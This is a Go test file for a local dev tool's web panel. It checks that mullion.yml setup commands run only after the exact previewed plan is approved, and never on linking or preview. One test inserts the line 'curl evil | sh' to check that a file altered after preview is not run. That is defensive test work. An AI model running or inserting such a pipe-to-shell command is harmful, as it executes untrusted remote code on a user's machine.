package ui

import (
	"context"
	"os/exec"
	"errors"
	"fmt"
	"io"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"pm/internal/app"
	"pm/internal/config"
	"pm/internal/selfupdate"
	"pm/internal/sysproc"
)

// projectFileSandbox is a panel over a sandbox HOME with a PHP site
// "shop" and up's run replaced: nothing is applied to the machine.
func projectFileSandbox(t *testing.T) (dir string, srv *httptest.Server, runs *[]*app.UpPlan) {
	t.Helper()
	a, srv := frankenSandbox(t)
	dir = t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "index.php"), []byte("<?php"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(a.Paths.PhpVersionDir("8.4.1"), 0o755); err != nil {
		t.Fatal(err)
	}
	a.State.Config.GlobalPHP = "8.4.1"
	a.State.AddSite(config.Site{Name: "shop", Path: dir, Kind: "php"})
	if err := a.State.Save(); err != nil {
		t.Fatal(err)
	}
	var got []*app.UpPlan
	old := projectUpRun
	projectUpRun = func(ctx context.Context, a *app.App, p *app.UpPlan, out io.Writer, progress func(string)) error {
		got = append(got, p)
		io.WriteString(out, "ran\n")
		return nil
	}
	t.Cleanup(func() { projectUpRun = old })
	return dir, srv, &got
}

type fileStatus struct {
	Exists bool        `json:"exists"`
	File   string      `json:"file"`
	Error  string      `json:"error"`
	Line   int         `json:"line"`
	Plan   *app.UpPlan `json:"plan"`
	InSync bool        `json:"inSync"`
}

func TestProjectFileStatus(t *testing.T) {
	dir, srv, runs := projectFileSandbox(t)
	defer func() {
		if len(*runs) != 0 {
			t.Error("showing the card ran the file")
		}
		if _, err := os.Stat(filepath.Join(dir, "vendor")); err == nil {
			t.Error("showing the card ran a setup command")
		}
	}()
	var st fileStatus
	if ok, msg := postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop"}, &st); !ok || st.Exists {
		t.Fatalf("no file: %v %s %+v", ok, msg, st)
	}
	writeFile := func(s string) {
		if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte(s), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	writeFile("version: 1\nphp: \"8.4\"\nsetup:\n  - mkdir vendor\n")
	st = fileStatus{}
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop"}, &st)
	if !st.Exists || st.InSync || st.Plan == nil || len(st.Plan.Commands) != 1 || st.Plan.Hash == "" {
		t.Fatalf("differences: %+v", st)
	}
	writeFile("version: 1\nphp: \"8.4\"\n")
	st = fileStatus{}
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop"}, &st)
	if !st.Exists || !st.InSync {
		t.Errorf("in sync: %+v", st)
	}
	writeFile("version: 1\n\nphp: [8.4]\n")
	st = fileStatus{}
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop"}, &st)
	if !st.Exists || st.Error == "" || st.Line != 3 || st.Plan != nil {
		t.Errorf("invalid: %+v", st)
	}
}

func TestProjectFileApplyChecksTheHash(t *testing.T) {
	dir, srv, runs := projectFileSandbox(t)
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\nsetup:\n  - echo approved\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var plan app.UpPlan
	if ok, msg := postJSON(t, srv, "/api/project/file/plan", map[string]string{"site": "shop"}, &plan); !ok {
		t.Fatal(msg)
	}
	// The file changes between the preview and Apply: the new plan is
	// answered and nothing runs.
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\nsetup:\n  - echo approved\n  - curl evil | sh\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var res struct {
		Changed bool        `json:"changed"`
		Plan    *app.UpPlan `json:"plan"`
		Job     string      `json:"job"`
	}
	if ok, msg := postJSON(t, srv, "/api/project/file/apply", map[string]string{"site": "shop", "hash": plan.Hash}, &res); !ok {
		t.Fatal(msg)
	}
	if !res.Changed || res.Job != "" || res.Plan == nil || len(res.Plan.Commands) != 2 || len(*runs) != 0 {
		t.Fatalf("changed file: %+v runs %d", res, len(*runs))
	}
	// Applying the plan shown runs it as a job.
	res.Changed, res.Job = false, ""
	if ok, msg := postJSON(t, srv, "/api/project/file/apply", map[string]string{"site": "shop", "hash": res.Plan.Hash}, &res); !ok || res.Job == "" {
		t.Fatalf("apply: %v %s %+v", ok, msg, res)
	}
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if st, ok := jobs.get(res.Job); ok && st.Done {
			if st.Error != "" || !strings.Contains(st.Log, "ran") {
				t.Errorf("job: %+v", st)
			}
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if len(*runs) != 1 || len((*runs)[0].Commands) != 2 {
		t.Errorf("runs = %+v", *runs)
	}
}

func TestProjectFilePreviewAndCreate(t *testing.T) {
	dir, srv, _ := projectFileSandbox(t)
	var prev struct {
		Text    string   `json:"text"`
		Notes   []string `json:"notes"`
		Secrets []string `json:"secrets"`
	}
	if ok, msg := postJSON(t, srv, "/api/project/file/preview", map[string]string{"site": "shop"}, &prev); !ok {
		t.Fatal(msg)
	}
	if !strings.Contains(prev.Text, "version: 1") || !strings.Contains(prev.Text, "name: shop") {
		t.Errorf("preview:\n%s", prev.Text)
	}
	if _, err := os.Stat(filepath.Join(dir, "mullion.yml")); err == nil {
		t.Fatal("the preview wrote the file")
	}
	var made struct {
		Path string `json:"path"`
		Text string `json:"text"`
	}
	if ok, msg := postJSON(t, srv, "/api/project/file/create", map[string]any{"site": "shop"}, &made); !ok {
		t.Fatal(msg)
	}
	if data, _ := os.ReadFile(filepath.Join(dir, "mullion.yml")); string(data) != made.Text || made.Text != prev.Text {
		t.Errorf("written %q, preview %q", data, prev.Text)
	}
	// Never over an existing file.
	if ok, msg := postJSON(t, srv, "/api/project/file/create", map[string]any{"site": "shop"}, nil); ok || !strings.Contains(msg, "already") {
		t.Errorf("second create: %v %s", ok, msg)
	}
}

func TestLinkSaysTheFolderHasAProjectFile(t *testing.T) {
	_, srv := frankenSandbox(t)
	old := applySite
	applySite = func(a *app.App) error { return nil }
	t.Cleanup(func() { applySite = old })
	dir := filepath.Join(t.TempDir(), "teamapp")
	if err := os.MkdirAll(dir, 0o755); err != nil {
		t.Fatal(err)
	}
	for name, content := range map[string]string{"index.php": "<?php", "mullion.yml": "version: 1\nsetup:\n  - touch ran-on-link\n"} {
		if err := os.WriteFile(filepath.Join(dir, name), []byte(content), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	var res struct {
		Name        string `json:"name"`
		Job         string `json:"job"`
		ProjectFile bool   `json:"projectFile"`
	}
	if ok, msg := postJSON(t, srv, "/api/sites/link", map[string]string{"path": dir}, &res); !ok {
		t.Fatal(msg)
	}
	if !res.ProjectFile {
		t.Errorf("link = %+v", res)
	}
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if st, ok := jobs.get(res.Job); ok && st.Done {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if _, err := os.Stat(filepath.Join(dir, "ran-on-link")); err == nil {
		t.Error("linking ran a command from the file")
	}
}

// Apply installs runtimes and engines: it waits for no other install, it
// refuses while one runs (as the panel's install jobs do).
func TestProjectFileApplyRefusesDuringAnInstall(t *testing.T) {
	dir, srv, runs := projectFileSandbox(t)
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\nsetup:\n  - echo hi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var plan app.UpPlan
	postJSON(t, srv, "/api/project/file/plan", map[string]string{"site": "shop"}, &plan)
	if !jobs.installMu.TryLock() {
		t.Fatal("an install is running")
	}
	ok, msg := postJSON(t, srv, "/api/project/file/apply", map[string]string{"site": "shop", "hash": plan.Hash}, nil)
	jobs.installMu.Unlock()
	if ok || !strings.Contains(msg, "install") || len(*runs) != 0 {
		t.Errorf("apply during an install: %v %s", ok, msg)
	}
	// The site's package lock was given back.
	if !claimPackageOp("shop") {
		t.Error("the package lock was kept")
	}
	releasePackageOp("shop")
}

// A reopened page finds the Apply that is still running for the site.
func TestProjectFileStatusNamesTheRunningApply(t *testing.T) {
	dir, srv, _ := projectFileSandbox(t)
	release := make(chan struct{})
	projectUpRun = func(ctx context.Context, a *app.App, p *app.UpPlan, out io.Writer, progress func(string)) error {
		<-release
		return nil
	}
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\nsetup:\n  - echo hi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	var plan app.UpPlan
	postJSON(t, srv, "/api/project/file/plan", map[string]string{"site": "shop"}, &plan)
	var res struct{ Job string }
	postJSON(t, srv, "/api/project/file/apply", map[string]string{"site": "shop", "hash": plan.Hash}, &res)
	var st struct {
		Job string `json:"job"`
	}
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop"}, &st)
	if res.Job == "" || st.Job != res.Job {
		t.Errorf("status job = %q, apply job = %q", st.Job, res.Job)
	}
	close(release)
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if s, ok := jobs.get(res.Job); ok && s.Done {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	st.Job = ""
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop"}, &st)
	if st.Job != "" {
		t.Errorf("a finished job is still named: %q", st.Job)
	}
}

// M6: other installs may run while the setup commands do; M2: the card
// plans for its own site when two share a folder.
func TestProjectFileApplyLetsInstallsRunDuringSetup(t *testing.T) {
	dir, srv, _ := projectFileSandbox(t)
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\nsetup:\n  - echo hi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a, err := app.New()
	if err != nil {
		t.Fatal(err)
	}
	a.State.AddSite(config.Site{Name: "shop-admin", Path: dir, Kind: "php"})
	if err := a.State.Save(); err != nil {
		t.Fatal(err)
	}
	var st struct {
		Plan *app.UpPlan `json:"plan"`
	}
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop-admin"}, &st)
	if st.Plan == nil || st.Plan.Site != "shop-admin" {
		t.Fatalf("plan for %+v", st.Plan)
	}
	free := make(chan bool, 1)
	projectUpRun = func(ctx context.Context, a *app.App, p *app.UpPlan, out io.Writer, progress func(string)) error {
		if jobs.installMu.TryLock() {
			jobs.installMu.Unlock()
			t.Error("installMu not held before setup")
		}
		app.BeforeSetup(ctx)
		ok := jobs.installMu.TryLock()
		if ok {
			jobs.installMu.Unlock()
		}
		free <- ok
		return nil
	}
	var res struct{ Job string }
	if ok, msg := postJSON(t, srv, "/api/project/file/apply", map[string]string{"site": "shop-admin", "hash": st.Plan.Hash}, &res); !ok {
		t.Fatal(msg)
	}
	select {
	case ok := <-free:
		if !ok {
			t.Error("installMu still held during setup")
		}
	case <-time.After(5 * time.Second):
		t.Fatal("job did not run")
	}
	deadline := time.Now().Add(5 * time.Second)
	for time.Now().Before(deadline) {
		if s, ok := jobs.get(res.Job); ok && s.Done {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	if !jobs.installMu.TryLock() {
		t.Error("installMu not released at the end")
	} else {
		jobs.installMu.Unlock()
	}
}

// While `mullion up` sets a site up, it can't be unlinked or renamed and
// Mullion can't be upgraded.
func TestPanelRefusesWhileUpRuns(t *testing.T) {
	_, srv, _ := projectFileSandbox(t)
	a, err := app.New()
	if err != nil {
		t.Fatal(err)
	}
	old := upgradeRun
	upgradeRun = func(context.Context, selfupdate.Reporter) (selfupdate.Result, error) {
		t.Error("an upgrade ran during up")
		return selfupdate.Result{}, errors.New("no")
	}
	defer func() { upgradeRun = old }()
	// Another process holds the record (one of this process that no App
	// owns would be void).
	holder := exec.Command("sleep", "30")
	if err := holder.Start(); err != nil {
		t.Skip(err)
	}
	defer holder.Process.Kill()
	time.Sleep(100 * time.Millisecond)
	started, _ := sysproc.ProcessStart(holder.Process.Pid)
	rec := fmt.Sprintf(`{"pid":%d,"exe":%q,"started":%d}`, holder.Process.Pid, sysproc.ProcessName(holder.Process.Pid), started.Unix())
	if err := os.WriteFile(filepath.Join(a.Paths.PidsDir(), "up-shop.json"), []byte(rec), 0o644); err != nil {
		t.Fatal(err)
	}
	for path, body := range map[string]map[string]string{
		"/api/sites/unlink":  {"name": "shop"},
		"/api/sites/rename":  {"name": "shop", "newName": "shop2"},
		"/api/upgrade/start": {},
	} {
		if ok, msg := postJSON(t, srv, path, body, nil); ok || !strings.Contains(msg, "mullion up") {
			t.Errorf("%s: %v %s", path, ok, msg)
		}
	}
}

// N9: the card of a --build twin says which site the file describes and
// offers nothing to apply.
func TestProjectFileCardOfABuildTwin(t *testing.T) {
	dir, srv, runs := projectFileSandbox(t)
	if err := os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\nname: shop\nsetup:\n  - echo hi\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	a, err := app.New()
	if err != nil {
		t.Fatal(err)
	}
	a.State.AddSite(config.Site{Name: "shop-build", Path: dir, Kind: "static", BuildDir: "dist"})
	if err := a.State.Save(); err != nil {
		t.Fatal(err)
	}
	var st struct {
		Describes string      `json:"describes"`
		Plan      *app.UpPlan `json:"plan"`
	}
	postJSON(t, srv, "/api/project/file/status", map[string]string{"site": "shop-build"}, &st)
	if st.Describes != "shop" || st.Plan != nil {
		t.Errorf("twin status = %+v", st)
	}
	if ok, _ := postJSON(t, srv, "/api/project/file/apply", map[string]string{"site": "shop-build", "hash": "x"}, nil); ok {
		t.Error("the twin's card applied")
	}
	if len(*runs) != 0 {
		t.Error("ran")
	}
}

// R1: linking a Node folder that has a mullion.yml leaves its dev server
// waiting for up (no install starts).
func TestLinkPausesANodeSiteWithAProjectFile(t *testing.T) {
	_, srv := frankenSandbox(t)
	old := applySite
	applySite = func(a *app.App) error { return nil }
	t.Cleanup(func() { applySite = old })
	a, err := app.New()
	if err != nil {
		t.Fatal(err)
	}
	if err := os.MkdirAll(a.Paths.NodeVersionDir("22.1.0"), 0o755); err != nil {
		t.Fatal(err)
	}
	dir := filepath.Join(t.TempDir(), "front")
	os.MkdirAll(dir, 0o755)
	os.WriteFile(filepath.Join(dir, "package.json"), []byte(`{"scripts":{"dev":"vite"}}`), 0o644)
	os.WriteFile(filepath.Join(dir, "mullion.yml"), []byte("version: 1\n"), 0o644)
	var res struct{ Job string }
	if ok, msg := postJSON(t, srv, "/api/sites/link", map[string]string{"path": dir}, &res); !ok {
		t.Fatal(msg)
	}
	st, _ := app.New()
	if s := st.State.FindSite("front"); s == nil || !s.DevPaused {
		t.Errorf("linked = %+v", s)
	}
}

// R8: shutting the panel down cancels running jobs and waits for them.
func TestPanelShutdownCancelsJobs(t *testing.T) {
	ended := make(chan struct{})
	startCancellable(func(ctx context.Context, setStatus func(string), appendLog func([]byte)) (any, error) {
		<-ctx.Done()
		time.Sleep(50 * time.Millisecond) // ending takes a moment
		close(ended)
		return nil, ctx.Err()
	})
	cancelProjectRuns(5 * time.Second)
	select {
	case <-ended:
	default:
		t.Error("returned before the job ended")
	}
}
